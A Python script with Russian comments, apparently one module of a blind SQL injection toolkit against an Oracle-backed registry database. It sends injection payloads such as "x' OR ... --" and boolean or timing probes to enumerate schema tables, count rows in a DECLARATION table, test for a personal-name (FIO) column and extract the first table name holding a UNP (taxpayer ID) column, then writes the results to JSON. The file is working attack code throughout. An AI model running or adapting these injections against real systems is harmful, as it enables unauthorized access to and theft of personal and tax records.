"""Разведка по таблицам реестра, найденным через колонку UNP (F-14).

Известно: в схеме 62 таблицы, колонку UNP имеют 9 из них, первая по
алфавиту — DECLARATION. Здесь снимаются счётчики и состав колонок.

    python3 unp_probe.py        → data/grp/unp_tables.json
"""
import json
import os
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from extract import probe_payload  # noqa: E402
from schema import count_of, extract_string  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')


def probe(payload):
    ok, elapsed, st, size = probe_payload(payload)
    return ok, round(elapsed, 2), st, size


def main():
    out = {}

    # 1. Счётчик строк и колонок в DECLARATION.
    rows = count_of('(SELECT COUNT(*) FROM DECLARATION)', 0, 1 << 26)
    cols = count_of("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE TABLE_NAME='DECLARATION')", 0, 1 << 8)
    out['declaration'] = {'rows': rows, 'columns': cols}
    print('DECLARATION: строк %d, колонок %d' % (rows, cols), flush=True)

    # 2. Есть ли в DECLARATION колонка FIO (внешний запрос фильтрует по fio).
    has_fio = probe("x' OR (SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='FIO' AND TABLE_NAME='DECLARATION')=1 --")
    out['declaration']['hasFio'] = has_fio[0]
    print('DECLARATION: колонка FIO — %s' % ('есть' if has_fio[0] else 'нет'), flush=True)

    # 3. FIO видна во внешней области запроса?
    fio_scope = probe("x' OR FIO IS NOT NULL --")
    out['fioInScope'] = fio_scope[0]
    print('FIO в области внешнего запроса: %s' % ('да' if fio_scope[0] else 'нет'), flush=True)

    # 4. Сколько таблиц схемы имеют колонку FIO.
    fio_tables = count_of("(SELECT COUNT(*) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME='FIO')", 0, 1 << 8)
    out['tablesWithFio'] = fio_tables
    print('таблиц с колонкой FIO: %d' % fio_tables, flush=True)

    # 5. Первая и последняя по алфавиту таблица с колонкой UNP.
    out['unpTables'] = 9
    out['unpFirst'] = extract_string('(SELECT MIN(TABLE_NAME) FROM USER_TAB_COLUMNS WHERE COLUMN_NAME=\'UNP\')', 24)
    print('первая UNP-таблица: %s' % out['unpFirst'], flush=True)

    path = os.path.join(DATA, 'unp_tables.json')
    with open(path, 'w', encoding='utf8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
